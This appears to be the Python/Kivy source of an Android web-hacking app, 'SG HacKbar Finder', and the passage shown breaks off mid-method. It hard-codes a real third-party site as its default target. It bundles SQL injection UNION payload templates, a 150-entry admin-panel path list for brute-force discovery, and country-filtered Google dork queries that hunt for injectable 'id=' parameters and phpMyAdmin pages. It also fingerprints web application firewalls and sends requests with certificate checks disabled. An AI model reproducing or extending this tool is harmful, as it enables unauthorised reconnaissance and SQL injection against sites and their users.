#!/usr/bin/env python3
"""
X2.0 / SG HacKbar Finder — Sigma Team X2.0
Dev: Md Somrat Hossian
Full Android Production Build:
- Top 5 Glowing Icons (Undo, Redo, Edit, Eye, More) with bundled/system icon font
- 4-Row Real Button Layout
- Live Bottom WebView (42%) synced per path
- Real DNS Check, VPN/Proxy Router, Search Engine, Custom Queries
- 1..150 Auto Paths, Thread-safe scan engine, Consent gate
"""

import json
import os
import re
import socket
import ssl
import threading
import time
import urllib.error
import urllib.parse
import urllib.request

from kivy.app import App
from kivy.clock import Clock
from kivy.core.clipboard import Clipboard
from kivy.core.text import LabelBase
from kivy.core.window import Window
from kivy.metrics import dp
from kivy.resources import resource_find
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.button import Button
from kivy.uix.checkbox import CheckBox
from kivy.uix.label import Label
from kivy.uix.popup import Popup
from kivy.uix.progressbar import ProgressBar
from kivy.uix.scrollview import ScrollView
from kivy.uix.spinner import Spinner
from kivy.uix.textinput import TextInput

BG = (0.02, 0.03, 0.05, 1)
PANEL = (0.05, 0.09, 0.14, 1)
PANEL_LIGHT = (0.08, 0.14, 0.20, 1)
GREEN = (0.12, 0.88, 0.52, 1)
CYAN = (0.10, 0.80, 0.96, 1)
ORANGE = (0.95, 0.58, 0.14, 1)
RED = (0.90, 0.22, 0.28, 1)
TEXT = (0.88, 0.92, 0.96, 1)
MUTED = (0.50, 0.58, 0.66, 1)
GLOW_GREEN = (0.22, 0.95, 0.60, 1)

Window.clearcolor = BG

TITLE = "X2.0 / SG HacKbar"
DEV = "Md Somrat Hossian"
HIDDEN_TARGET = "https://www.tagoreweb.in/index.php?id=1"
MAX_PATHS = 150
CUSTOM_FILE = "custom_queries.json"
BROWSE_DWELL = 10.0
WEBVIEW_HEIGHT_RATIO = 0.42

_PROXY_URL = ""
_VPN_ACTIVE = False


def _register_icon_font():
    bundled = [
        "assets/fonts/DejaVuSans.ttf",
        "fonts/DejaVuSans.ttf",
        "assets/fonts/NotoSansSymbols-Regular.ttf",
        "fonts/NotoSansSymbols-Regular.ttf",
        "DejaVuSans.ttf",
    ]
    for rel in bundled:
        p = resource_find(rel)
        if p and os.path.isfile(p):
            try:
                LabelBase.register(name="IconFont", fn_regular=p)
                return "IconFont"
            except Exception:
                pass
    system = [
        "/system/fonts/NotoSansSymbols-Regular.ttf",
        "/system/fonts/NotoSansSymbols2-Regular.ttf",
        "/system/fonts/DroidSansFallback.ttf",
        "/system/fonts/NotoSansBengali-Regular.ttf",
        "/usr/share/fonts/truetype/dejavu/DejaVuSans.ttf",
    ]
    for p in system:
        if p and os.path.isfile(p):
            try:
                LabelBase.register(name="IconFont", fn_regular=p)
                return "IconFont"
            except Exception:
                pass
    return "Roboto"


ICON_FONT = _register_icon_font()

_BASE_ADMIN = [
    "admin", "admin/", "administrator", "admin/login", "admin/login.php",
    "admin/index.php", "admin.php", "adminpanel", "admin-panel", "admin_area",
    "wp-admin", "wp-login.php", "wp-admin/admin.php", "manager", "management",
    "cpanel", "phpmyadmin", "pma", "myadmin", "mysql",
    "dbadmin", "login", "login.php", "login.html", "signin", "sign-in",
    "dashboard", "controlpanel", "control-panel", "panel", "backend",
    "admin/login.aspx", "admin/login.jsp", "admin/login.do", "user/admin",
    "users/admin", "staff", "moderator", "administrator/login", "admin/auth",
    "admin/signin", "admin/login.html", "admin/index.html", "admin/home",
    "secure", "secure/admin", "private", "internal",
]
ADMIN_PATHS_150 = (
    _BASE_ADMIN
    + [f"admin{i}" for i in range(1, 71)]
    + [f"panel{i}" for i in range(1, 30)]
)[:MAX_PATHS]

UNION = {
    "None": "",
    "UNION SELECT 1,2,3": "UNION+SELECT+1,2,{}--+-",
    "UNION SELECT null": "UNION+SELECT+{}--+-",
    "UNION(SELECT(1))": "UNION(SELECT({}))--+-",
    "JOIN METHOD": "JOIN+{}--+-",
    "UNION SELECT HAXOR": "UNION+SELECT+0X{}--+-",
}

WAF_SIGS = [
    ("Cloudflare", r"cloudflare|cf-ray|__cfduid|cf-chl"),
    ("Sucuri", r"sucuri|x-sucuri-id"),
    ("AWS WAF", r"awswaf|aws-waf|x-amzn-errortype"),
    ("Akamai", r"akamaighost|akamai|x-akamai"),
    ("Imperva", r"incap_ses|visid_incap|x-iinfo|imperva"),
    ("F5", r"bigip|f5-asm"),
    ("ModSecurity", r"mod_security|modsecurity|owasp.*crs"),
    ("Wordfence", r"wordfence|wfvt_"),
    ("Generic WAF", r"access denied|request blocked|firewall|waf"),
]

ENGINES = {
    "Google": "https://www.google.com/search?q={q}",
    "Images": "https://www.google.com/search?tbm=isch&q={q}",
    "Bing": "https://www.bing.com/search?q={q}",
    "DuckDuckGo": "https://duckduckgo.com/?q={q}",
    "Yahoo": "https://search.yahoo.com/search?p={q}",
    "Brave": "https://search.brave.com/search?q={q}",
}

COUNTRIES = [
    ("India", "IN"), ("Bangladesh", "BD"), ("USA", "US"),
    ("UK", "GB"), ("Global", ""),
]

AUTO_INURL_LIST = [
    'inurl:"browse_item_details.php"',
    'inurl:"index.php?id="',
    'inurl:"product.php?id="',
    'inurl:"page.php?page_id="',
    'inurl:"news.php?id="',
    'inurl:"view.php?id="',
    'inurl:"item.php?id="',
    'inurl:"detail.php?id="',
    'inurl:"category.php?id="',
    'inurl:"admin/login.php"',
    'inurl:"/wp-admin/"',
    'inurl:"phpmyadmin"',
    'inurl:"gallery.php?id="',
    'inurl:"download.php?file="',
    'inurl:"search.php?q="',
]


def _android_toast(msg: str):
    try:
        from jnius import autoclass, cast
        PythonActivity = autoclass("org.kivy.android.PythonActivity")
        Toast = autoclass("android.widget.Toast")
        String = autoclass("java.lang.String")
        activity = PythonActivity.mActivity

        def _run(dt):
            try:
                Toast.makeText(activity, cast("java.lang.CharSequence", String(msg)), Toast.LENGTH_SHORT).show()
            except Exception:
                pass
        Clock.schedule_once(_run, 0)
    except Exception:
        pass


def _build_opener():
    if _PROXY_URL:
        handler = urllib.request.ProxyHandler({"http": _PROXY_URL, "https": _PROXY_URL})
        return urllib.request.build_opener(
            handler,
            urllib.request.HTTPSHandler(context=ssl._create_unverified_context()),
        )
    return urllib.request.build_opener(
        urllib.request.HTTPSHandler(context=ssl._create_unverified_context())
    )


def fetch(url: str, timeout: float = 5.0):
    try:
        req = urllib.request.Request(
            url, headers={"User-Agent": "Mozilla/5.0 (Linux; Android 13) X2.0-Hackbar"}
        )
        opener = _build_opener()
        with opener.open(req, timeout=timeout) as resp:
            body = resp.read().decode("utf-8", errors="replace")
            hdrs = {k.lower(): v for k, v in resp.headers.items()}
            return resp.status, body, hdrs
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", errors="replace") if exc.fp else ""
        hdrs = {k.lower(): v for k, v in exc.headers.items()} if exc.headers else {}
        return exc.code, body, hdrs
    except Exception:
        return 0, "", {}


def detect_waf(hdrs: dict, body: str, code: int) -> str:
    blob = " ".join(f"{k}:{v}" for k, v in hdrs.items()).lower() + " " + body[:1500].lower()
    for name, pat in WAF_SIGS:
        if re.search(pat, blob):
            return name
    if code in (403, 406, 429):
        return "Generic WAF / Rate-Limit"
    return ""


def clean_result_url(url: str) -> str:
    u = (url or "").strip()
    if not u:
        return ""
    if "google." in u and "/url?" in u:
        qs = urllib.parse.parse_qs(urllib.parse.urlparse(u).query)
        if "q" in qs and qs["q"]:
            u = urllib.parse.unquote(qs["q"][0])
        elif "url" in qs and qs["url"]:
            u = urllib.parse.unquote(qs["url"][0])
    parsed = urllib.parse.urlparse(u)
    if not parsed.scheme:
        u = "https://" + u
        parsed = urllib.parse.urlparse(u)
    path = parsed.path or "/"
    clean = f"{parsed.scheme}://{parsed.netloc}{path}"
    if parsed.query:
        qs = urllib.parse.parse_qs(parsed.query, keep_blank_values=True)
        for bad in ("utm_source", "utm_medium", "utm_campaign", "gclid", "fbclid"):
            qs.pop(bad, None)
        enc = urllib.parse.urlencode(qs, doseq=True)
        if enc:
            clean += "?" + enc
    return clean


def style_btn(b, color=PANEL, fg=TEXT, fs=dp(8.5), h=dp(27)):
    b.background_normal = ""
    b.background_color = color
    b.color = fg
    b.bold = True
    b.font_size = fs
    b.size_hint_y = None
    b.size_hint_x = 1
    b.height = h
    return b


class Root(BoxLayout):
    def __init__(self, **kw):
        super().__init__(orientation="vertical", padding=dp(4), spacing=dp(2), **kw)

        self.logs = []
        self.path_lines = []
        self._lock = threading.Lock()
        self._dirty_logs = False
        self._dirty_paths = False
        self.running = False
        self.scan_token = 0
        self.dwell = BROWSE_DWELL
        self.webview = None
        self.webview_layout = None
        self.status_text = f"Ready | 1..{MAX_PATHS} paths @ 10s browse"
        self.status_color = MUTED
        self.progress_val = 0
        self.column_count = None
        self.net_fail_streak = 0
        self.custom_queries = []

        self.url_history = []
        self.url_hist_idx = -1

        self._custom_popup = None
        self._proxy_popup = None
        self._search_popup = None
        self._link_popup = None
        self._more_popup = None
        self._link_target = ""
        self._search_url_label = None
        self._search_input = None
        self._search_status = None
        self._search_result_label = None
        self._current_engine = "Google"
        self._inurl_index = 0
        self._current_result_url = HIDDEN_TARGET
        self._country_spinner = None
        self._vpn_status_label = None
        self._proxy_input = None
        self._custom_title_input = None
        self._custom_text_input = None

        self._load_custom_queries()
        self._init_webview()
        self._build_ui()
        Clock.schedule_interval(self._flush_ui, 0.2)

    def _custom_file_path(self) -> str:
        return os.path.join(os.path.dirname(os.path.abspath(__file__)), CUSTOM_FILE)

    def _load_custom_queries(self):
        path = self._custom_file_path()
        if os.path.isfile(path):
            try:
                with open(path, "r", encoding="utf-8") as fh:
                    data = json.load(fh)
                if isinstance(data, list):
                    self.custom_queries = [
                        {"title": str(x.get("title", "")), "query": str(x.get("query", ""))}
                        for x in data if isinstance(x, dict) and x.get("query")
                    ]
            except Exception:
                self.custom_queries = []

    def _save_custom_queries(self):
        try:
            with open(self._custom_file_path(), "w", encoding="utf-8") as fh:
                json.dump(self.custom_queries, fh, ensure_ascii=False, indent=2)
        except Exception as exc:
            self.log(f"[CUSTOM SAVE ERR] {exc}")

    def _init_webview(self):
        try:
            from jnius import autoclass
            from android.runnable import run_on_ui_thread

            WebView = autoclass("android.webkit.WebView")
            WebViewClient = autoclass("android.webkit.WebViewClient")
            WebSettings = autoclass("android.webkit.WebSettings")
            PythonActivity = autoclass("org.kivy.android.PythonActivity")
            FrameLayout = autoclass("android.widget.FrameLayout")
            ViewGroup = autoclass("android.view.ViewGroup")
            Gravity = autoclass("android.view.Gravity")
            Color = autoclass("android.graphics.Color")

            activity = PythonActivity.mActivity

            @run_on_ui_thread
            def create_wv():
                container = FrameLayout(activity)
                container.setBackgroundColor(Color.parseColor("#0A0F14"))

                wv = WebView(activity)
                st = wv.getSettings()
                st.setJavaScriptEnabled(True)
                st.setDomStorageEnabled(True)
                st.setDatabaseEnabled(True)
                try:
                    st.setMixedContentMode(0)
                except Exception:
                    pass
                st.setBuiltInZoomControls(True)
                st.setDisplayZoomControls(False)
                st.setLoadWithOverviewMode(True)
                st.setUseWideViewPort(True)
                st.setSupportZoom(True)
                wv.setWebViewClient(WebViewClient())
                wv.setBackgroundColor(Color.parseColor("#FFF8EE"))

                container.addView(wv)

                metrics = activity.getResources().getDisplayMetrics()
                h = int(metrics.heightPixels * WEBVIEW_HEIGHT_RATIO)
                lp = FrameLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, h
                )
                lp.gravity = Gravity.BOTTOM

                activity.addContentView(container, lp)
                self.webview = wv
                self.webview_layout = container
                try:
                    wv.loadUrl(HIDDEN_TARGET)
                except Exception:
                    pass

            Clock.schedule_once(lambda dt: create_wv(), 0.25)
        except Exception:
            self.webview = None
            self.webview_layout = None

    def _browse(self, url: str):
        if self.webview is None or not url:
            return

        def _do(dt):
            try:
                self.webview.stopLoading()
                self.webview.clearHistory()
                self.webview.loadUrl(url)
                self.webview.requestFocus()
            except Exception:
                pass

        Clock.schedule_once(_do, 0)

    def _row(self, h):
        return BoxLayout(size_hint_y=None, height=dp(h), spacing=dp(3))

    def _build_ui(self):
        hdr = BoxLayout(size_hint_y=None, height=dp(30), spacing=dp(4), padding=(dp(4), 0))
        hdr.add_widget(Label(
            text="[ SG HACKBAR / X2.0 ]", color=GREEN, bold=True,
            font_size=dp(10.5), halign="left", valign="middle"))

        ICON_MAP = {
            "undo": ("↶", "U"),
            "redo": ("↷", "R"),
            "edit": ("✏", "E"),
            "eye":  ("👁", "V"),
            "more": ("⋮", "..."),
        }

        def icon_btn(key, fn):
            sym, fallback = ICON_MAP[key]
            chosen = sym if ICON_FONT != "Roboto" else fallback
            b = Button(
                text=chosen, size_hint=(None, 1), width=dp(34),
                background_normal="", background_color=(0.02, 0.05, 0.04, 1),
                color=GLOW_GREEN, bold=True, font_size=dp(16),
                font_name=ICON_FONT if ICON_FONT != "Roboto" else "Roboto")
            b.bind(on_press=lambda _b: fn())
            return b

        hdr.add_widget(icon_btn("undo", self.on_undo))
        hdr.add_widget(icon_btn("redo", self.on_redo))
        hdr.add_widget(icon_btn("edit", self.on_edit_url))
        hdr.add_widget(icon_btn("eye", self.on_preview_eye))
        hdr.add_widget(icon_btn("more", self.on_more_menu))
        self.add_widget(hdr)

        self.url_input = TextInput(
            text=HIDDEN_TARGET, multiline=False,
            size_hint_y=None, height=dp(34),
            background_color=PANEL, foreground_color=TEXT,
            cursor_color=CYAN, font_size=dp(10), padding=(dp(5), dp(5)))
        self.add_widget(self.url_input)
        self._push_url_history(HIDDEN_TARGET)

        cfg = BoxLayout(size_hint_y=None, height=dp(24), spacing=dp(4))
        self.mode = Spinner(
            text="auto",
            values=("auto", "order", "group", "paths 1..150",
                    "admin 1..150", "union", "custom"),
            size_hint_x=0.36, background_color=CYAN,
            color=(0.02, 0.04, 0.06, 1), bold=True, font_size=dp(7.5), height=dp(24))
        self.union_spinner = Spinner(
            text="Union (optional)", values=list(UNION.keys()),
            size_hint_x=0.36, background_color=ORANGE,
            color=(0.02, 0.04, 0.06, 1), bold=True, font_size=dp(7.5), height=dp(24))
        self.consent_cb = CheckBox(
            active=False, size_hint=(None, 1), width=dp(22), color=GREEN)
        cfg.add_widget(self.mode)
        cfg.add_widget(self.union_spinner)
        cfg.add_widget(self.consent_cb)
        cfg.add_widget(Label(
            text="X2.0", color=GREEN, bold=True, font_size=dp(7.5),
            size_hint_x=0.14))
        self.add_widget(cfg)

        r1 = self._row(27)
        b_back = style_btn(Button(text="<"), color=PANEL_LIGHT, fg=TEXT, fs=dp(10), h=dp(27))
        b_back.size_hint_x = None
        b_back.width = dp(30)
        b_back.bind(on_press=self.on_back)

        b_fwd = style_btn(Button(text=">"), color=PANEL_LIGHT, fg=TEXT, fs=dp(10), h=dp(27))
        b_fwd.size_hint_x = None
        b_fwd.width = dp(30)
        b_fwd.bind(on_press=self.on_forward)

        b_clear = style_btn(Button(text="Clear"), color=(0.28, 0.07, 0.1, 1), fg=TEXT, fs=dp(8.5), h=dp(27))
        b_clear.bind(on_press=self.on_clear)

        b_reload = style_btn(Button(text="Reload"), color=PANEL_LIGHT, fg=TEXT, fs=dp(8.5), h=dp(27))
        b_reload.bind(on_press=self.on_reload)

        b_exec = style_btn(Button(text="Execute"), color=(0.05, 0.32, 0.2, 1), fg=GREEN, fs=dp(9), h=dp(27))
        b_exec.bind(on_press=self.on_execute)

        for b in (b_back, b_fwd, b_clear, b_reload, b_exec):
            r1.add_widget(b)
        self.add_widget(r1)

        r2 = self._row(28)
        for label, col, fg, fn in [
            ("Paste", PANEL_LIGHT, TEXT, self.on_paste),
            ("Copy", (0.08, 0.24, 0.34, 1), CYAN, self.on_copy_link),
            ("Share App", (0.16, 0.22, 0.38, 1), TEXT, self.on_share_app),
            ("Custom Query", (0.38, 0.22, 0.05, 1), ORANGE, self.open_custom_query_popup),
        ]:
            b = style_btn(Button(text=label), color=col, fg=fg, fs=dp(8.5), h=dp(28))
            b.bind(on_press=lambda _b, f=fn: f())
            r2.add_widget(b)
        self.add_widget(r2)

        r3 = self._row(28)
        b_dns = style_btn(Button(text="DNS Check"), color=(0.06, 0.26, 0.34, 1),
                          fg=CYAN, fs=dp(8.2), h=dp(28))
        b_dns.bind(on_press=self.on_dns_check)

        b_vpn = style_btn(Button(text="Vpn/proxy"), color=(0.18, 0.08, 0.3, 1),
                          fg=(0.85, 0.65, 1, 1), fs=dp(8.2), h=dp(28))
        b_vpn.bind(on_press=self.open_vpn_proxy_popup)

        b_search = style_btn(Button(text="Search Engine"), color=(0.05, 0.28, 0.22, 1),
                             fg=GREEN, fs=dp(8.2), h=dp(28))
        b_search.bind(on_press=self.open_search_engine_ui)

        b_piske = style_btn(Button(text="Piske Pe"), color=PANEL,
                            fg=MUTED, fs=dp(8.2), h=dp(28))
        b_piske.bind(on_press=self.on_piske_pe)

        for b in (b_dns, b_vpn, b_search, b_piske):
            r3.add_widget(b)
        self.add_widget(r3)

        r4 = self._row(30)
        self.run_btn = Button(
            text=f"RUN 1..{MAX_PATHS} AUTO SCAN (10s each)",
            size_hint_x=0.74, background_normal="", background_color=GREEN,
            color=(0.01, 0.05, 0.03, 1), bold=True, font_size=dp(9.5))
        self.run_btn.bind(on_press=self.start_scan)
        self.stop_btn = Button(
            text="STOP", size_hint_x=0.26, disabled=True,
            background_normal="", background_color=RED,
            color=TEXT, bold=True, font_size=dp(9.5))
        self.stop_btn.bind(on_press=self.stop_scan)
        r4.add_widget(self.run_btn)
        r4.add_widget(self.stop_btn)
        self.add_widget(r4)

        self.progress = ProgressBar(max=100, value=0, size_hint_y=None, height=dp(5))
        self.add_widget(self.progress)
        self.status = Label(
            text=self.status_text, color=MUTED, font_size=dp(8),
            size_hint_y=None, height=dp(13))
        self.add_widget(self.status)

        split = BoxLayout(orientation="horizontal", size_hint_y=1, spacing=dp(3))
        left = BoxLayout(orientation="vertical", size_hint_x=0.56, spacing=dp(1))
        left.add_widget(Label(
            text="URL + PATHS (Live 1..150)", color=CYAN, bold=True,
            font_size=dp(8), size_hint_y=None, height=dp(15)))
        self.paths_scroll = ScrollView(size_hint=(1, 1))
        self.paths_label = Label(
            text="Waiting for scan...", halign="left", valign="top",
            size_hint_y=None, color=TEXT, font_size=dp(7.8))
        self.paths_label.bind(texture_size=self._resize_paths)
        self.paths_scroll.add_widget(self.paths_label)
        left.add_widget(self.paths_scroll)
        split.add_widget(left)

        right = BoxLayout(orientation="vertical", size_hint_x=0.44, spacing=dp(1))
        right.add_widget(Label(
            text="CONSOLE / DNS / VPN / WAF", color=ORANGE, bold=True,
            font_size=dp(8), size_hint_y=None, height=dp(15)))
        self.log_scroll = ScrollView(size_hint=(1, 1))
        self.out = Label(
            text="Console ready.", halign="left", valign="top",
            size_hint_y=None, color=TEXT, font_size=dp(7.8))
        self.out.bind(texture_size=self._resize_logs)
        self.log_scroll.add_widget(self.out)
        right.add_widget(self.log_scroll)
        split.add_widget(right)
        self.add_widget(split)

        self.bottom_spacer = BoxLayout(size_hint_y=None, height=dp(265))
        self.add_widget(self.bottom_spacer)

        self.add_widget(Label(
            text=f"Dev : {DEV}  |  Undo · Redo · Edit · Eye · More",
            font_size=dp(7.5), color=MUTED, size_hint_y=None, height=dp(12)))

    def _push_url_history(self, value):
        txt = (value or "").strip()
        if not txt:
            return
        if self.url_history and self.url_history[self.url_hist_idx] == txt:
            return
        self.url_history.append(txt)
        if len(self.url_history) > 50:
            self.url_history = self.url_history[-40:]
        self.url_hist_idx = len(self.url_history) - 1

    def _set_url_from_history(self, idx):
        if 0 <= idx < len(self.url_history):
            self.url_hist_idx = idx
            url = self.url_history[idx]
            self.url_input.text = url
            self.log(f"[HISTORY {idx+1}/{len(self.url_history)}] {url}")

    def on_undo(self):
        if self.url_hist_idx > 0:
            self._set_url_from_history(self.url_hist_idx - 1)
            self.set_status("Undo URL", CYAN)
        else:
            self.log("[UNDO] No earlier URL")
            _android_toast("No earlier URL")

    def on_redo(self):
        if self.url_hist_idx + 1 < len(self.url_history):
            self._set_url_from_history(self.url_hist_idx + 1)
            self.set_status("Redo URL", CYAN)
        else:
            self.log("[REDO] At latest URL")
            _android_toast("At latest URL")

    def on_edit_url(self):
        self._push_url_history(self.url_input.text)
        self.url_input.text = ""
        self.url_input.focus = True
        self.log("[EDIT] URL box cleared for custom write")
        self.set_status("Edit mode — type custom URL", CYAN)

    def on_preview_eye(self):
        url = clean_result_url(self.current_url())
        self.log(f"[EYE] Preview URL: {url}")
        self._browse(url)
        threading.Thread(target=self._eye_inspect_worker, args=(url,), daemon=True).start()
        self.set_status("Inspecting current page...", CYAN)

    def _eye_inspect_worker(self, url: str):
        code, body, hdrs = fetch(url, timeout=6.0)
        waf = detect_waf(hdrs, body, code)
        self.log(f"[EYE] HTTP {code} | Server: {hdrs.get('server', 'unknown')} | Type: {hdrs.get('content-type', 'unknown')}")
        if waf:
            self.log(f"[EYE] WAF: {waf}")
        text = re.sub(r"<script.*?</script>", " ", body, flags=re.S | re.I)
        text = re.sub(r"<[^>]+>", " ", text)
        text = re.sub(r"\s+", " ", text).strip()
        self.log(f"[SOURCE] {text[:400]}")
        self.set_status(f"HTTP {code} | {waf or 'No WAF'}", GREEN if code == 200 else ORANGE)

    def on_more_menu(self):
        layout = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(5))
        layout.add_widget(Label(
            text="More Actions", color=GREEN, bold=True, font_size=dp(11),
            size_hint_y=None, height=dp(22)))
        for label, fn in [
            ("View Source", self._more_view_source),
            ("Clear URL History", self._more_clear_history),
            ("Show WAF / Server Info", self.on_preview_eye),
            ("Show Full Console Log", self._more_show_log),
            ("About Sigma Team X2.0", self._more_about),
        ]:
            b = Button(
                text=label, size_hint_y=None, height=dp(36),
                background_normal="", background_color=PANEL_LIGHT,
                color=TEXT, bold=True, font_size=dp(10), halign="left")
            b.bind(on_press=lambda _b, f=fn: f())
            layout.add_widget(b)
        b_close = Button(text="Close", size_hint_y=None, height=dp(34),
                         background_normal="", background_color=RED,
                         color=TEXT, bold=True, font_size=dp(10))
        b_close.bind(on_press=lambda *_: self._more_popup.dismiss() if self._more_popup else None)
        layout.add_widget(b_close)
        self._more_popup = Popup(title="Menu", content=layout, size_hint=(0.88, 0.68),
                                 background_color=(0.04, 0.06, 0.09, 1))
        self._more_popup.open()

    def _more_view_source(self):
        if self._more_popup:
            self._more_popup.dismiss()
        threading.Thread(target=self._view_source_worker, daemon=True).start()

    def _view_source_worker(self):
        url = clean_result_url(self.current_url())
        code, body, _ = fetch(url, timeout=6.0)
        self.log(f"[SOURCE HTTP {code}] {url}")
        self.log(body[:2500] if body else "(empty body)")

    def _more_clear_history(self):
        self.url_history = [self.current_url()]
        self.url_hist_idx = 0
        self.log("[HISTORY] Cleared URL undo/redo history")
        if self._more_popup:
            self._more_popup.dismiss()

    def _more_show_log(self):
        if self._more_popup:
            self._more_popup.dismiss()
        with self._lock:
            full = "\n".join(self.logs[-120:])
        self.out.text = full or "Console is empty."
        self._resize_logs()

    def _more_about(self):
        if self._more_popup:
            self._more_popup.dismiss()
        self.log("SIGMA TEAM — X2.0 MISSION | Dev: Md Somrat Hossian")
        self.set_status("Sigma Team X2.0 · Save Bangladesh", GREEN)

    def open_search_engine_ui(self, *_):
        layout = BoxLayout(orientation="vertical", padding=dp(6), spacing=dp(5))
        top = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(6))
        title_row = BoxLayout(size_hint_y=None, height=dp(26))
        title_row.add_widget(Label(text="Sigma Browser", color=GREEN, bold=True,
                                   font_size=dp(13), halign="left", valign="middle"))
        b_auto = Button(text="Auto Inurl", size_hint=(None, 1), width=dp(92),
                        background_normal="", background_color=(0.35, 0.25, 0.05, 1),
                        color=(1, 0.8, 0.2, 1), bold=True, font_size=dp(9))
        b_auto.bind(on_press=self.on_sigma_auto_inurl)
        title_row.add_widget(b_auto)
        top.add_widget(title_row)

        qrow = BoxLayout(size_hint_y=None, height=dp(36), spacing=dp(4))
        self._search_input = TextInput(
            text='index of browse_item_details.php"', multiline=False,
            background_color=(0.06, 0.1, 0.18, 1), foreground_color=TEXT,
            cursor_color=GREEN, font_size=dp(11))
        b_go = Button(text="Go", size_hint=(None, 1), width=dp(64),
                      background_normal="", background_color=(0.08, 0.38, 0.24, 1),
                      color=GREEN, bold=True, font_size=dp(11))
        b_go.bind(on_press=self.on_sigma_go)
        qrow.add_widget(self._search_input)
        qrow.add_widget(b_go)
        top.add_widget(qrow)

        crow = BoxLayout(size_hint_y=None, height=dp(28), spacing=dp(6))
        crow.add_widget(Label(text="Country", color=CYAN, font_size=dp(9),
                              size_hint_x=0.25, halign="left", valign="middle"))
        self._country_spinner = Spinner(
            text="India", values=[c[0] for c in COUNTRIES],
            background_color=(0.06, 0.1, 0.18, 1), color=TEXT,
            bold=True, font_size=dp(9), size_hint_x=0.75)
        crow.add_widget(self._country_spinner)
        top.add_widget(crow)
        layout.add_widget(top)

        brow = BoxLayout(size_hint_y=None, height=dp(28), spacing=dp(4))
        b_back = Button(text="← Back", size_hint=(None, 1), width=dp(70),
                        background_normal="", background_color=(0.08, 0.12, 0.2, 1),
                        color=CYAN, bold=True, font_size=dp(9))
        b_back.bind(on_press=lambda *_: self._browse(self._current_result_url))
        self._search_url_label = Label(
            text=HIDDEN_TARGET, color=TEXT, font_size=dp(9),
            halign="left", valign="middle", shorten=True, shorten_from="right")
        b_copy = Button(text="Copy", size_hint=(None, 1), width=dp(58),
                        background_normal="", background_color=(0.08, 0.18, 0.26, 1),
                        color=CYAN, bold=True, font_size=dp(9))
        b_copy.bind(on_press=self.copy_current_clean_link)
        brow.add_widget(b_back)
        brow.add_widget(self._search_url_label)
        brow.add_widget(b_copy)
        layout.add_widget(brow)

        self._search_status = Label(text="Ready — tap Auto Inurl or Go",
                                    color=MUTED, font_size=dp(9),
                                    size_hint_y=None, height=dp(18))
        layout.add_widget(self._search_status)

        result_scroll = ScrollView(size_hint=(1, 1))
        self._search_result_label = Label(
            text="Search preview will appear here.", halign="left", valign="top",
            size_hint_y=None, color=TEXT, font_size=dp(9))
        self._search_result_label.bind(
            texture_size=lambda inst, val: setattr(inst, "height", max(val[1], dp(80))))
        result_scroll.add_widget(self._search_result_label)
        layout.add_widget(result_scroll)

        btn_row = BoxLayout(size_hint_y=None, height=dp(30), spacing=dp(4))
        b_opts = style_btn(Button(text="Link Options"), color=PANEL_LIGHT,
                           fg=CYAN, fs=dp(9), h=dp(30))
        b_opts.bind(on_press=lambda *_: self.show_link_menu(self._current_result_url))
        b_clean = style_btn(Button(text="Copy Clean Link"), color=(0.08, 0.24, 0.34, 1),
                            fg=CYAN, fs=dp(9), h=dp(30))
        b_clean.bind(on_press=self.copy_current_clean_link)
        btn_row.add_widget(b_opts)
        btn_row.add_widget(b_clean)
        layout.add_widget(btn_row)

        b_close = Button(text="Close Sigma Browser", size_hint_y=None, height=dp(32),
                         background_normal="", background_color=RED,
                         color=TEXT, bold=True, font_size=dp(10))
        b_close.bind(on_press=lambda *_: self._search_popup.dismiss() if self._search_popup else None)
        layout.add_widget(b_close)

        self._search_popup = Popup(title="Search Engine — Sigma Browser",
                                   content=layout, size_hint=(0.95, 0.86),
                                   background_color=(0.02, 0.04, 0.08, 1))
        self._search_popup.open()

    def on_sigma_auto_inurl(self, *_):
        q = AUTO_INURL_LIST[self._inurl_index % len(AUTO_INURL_LIST)]
        self._inurl_index += 1
        if self._search_input:
            self._search_input.text = q
        self.log(f"[AUTO INURL #{self._inurl_index}] {q}")
        self.on_sigma_go()

    def on_sigma_go(self, *_):
        q = self._search_input.text.strip() if self._search_input else ""
        if not q:
            return
        country = self._country_spinner.text if self._country_spinner else "Global"
        cc = dict(COUNTRIES).get(country, "")
        query = f"{q} (site:.{cc.lower()} OR site:.com)" if cc else q
        url = ENGINES.get(self._current_engine, ENGINES["Google"]).format(
            q=urllib.parse.quote(query))
        if self._search_url_label:
            self._search_url_label.text = url
        if self._search_status:
            self._search_status.text = f"Searching {self._current_engine}: {q}"
        self._browse(url)
        threading.Thread(target=self._search_fetch_worker, args=(url,), daemon=True).start()

    def _search_fetch_worker(self, url: str):
        code, body, _ = fetch(url, timeout=8.0)
        raw_links = re.findall(r'href=["\'](https?://[^"\'<>]+)["\']', body)
        cleaned = []
        for rl in raw_links:
            cu = clean_result_url(rl)
            if cu and "google." not in cu and "gstatic." not in cu and cu not in cleaned:
                cleaned.append(cu)
            if len(cleaned) >= 10:
                break
        if cleaned:
            self._current_result_url = cleaned[0]
        text = re.sub(r"<script.*?</script>", " ", body, flags=re.S | re.I)
        text = re.sub(r"<style.*?</style>", " ", text, flags=re.S | re.I)
        text = re.sub(r"<[^>]+>", " ", text)
        text = re.sub(r"\s+", " ", text).strip()
        snippet = "\n".join(f"▸ {l}" for l in cleaned[:8]) + "\n\n" + text[:2000]
        Clock.schedule_once(lambda dt: self._update_search_preview(code, snippet), 0)

    def _update_search_preview(self, code: int, snippet: str):
        if self._search_status:
            self._search_status.text = f"HTTP {code} — live results loaded"
        if self._search_result_label:
            self._search_result_label.text = snippet

    def copy_current_clean_link(self, *_):
        target = clean_result_url(self._current_result_url or self.current_url() or HIDDEN_TARGET)
        Clipboard.copy(target)
        self.log(f"[COPY LINK] {target}")
        self.set_status(f"Copied: {target}", GREEN)
        _android_toast("Link copied")

    def show_link_menu(self, url: str = ""):
        target = clean_result_url(url or self._current_result_url or self.current_url() or HIDDEN_TARGET)
        self._link_target = target
        layout = BoxLayout(orientation="vertical", padding=dp(8), spacing=dp(4))
        layout.add_widget(Label(text=target[:52], color=CYAN, font_size=dp(9),
                                size_hint_y=None, height=dp(20), halign="left"))
        for label, fn in [
            ("Open in new window", lambda *_: self._browse(self._link_target)),
            ("Preview page", lambda *_: self._browse(self._link_target)),
            ("Copy link address", self._link_copy_address),
            ("Copy link text", self._link_copy_address),
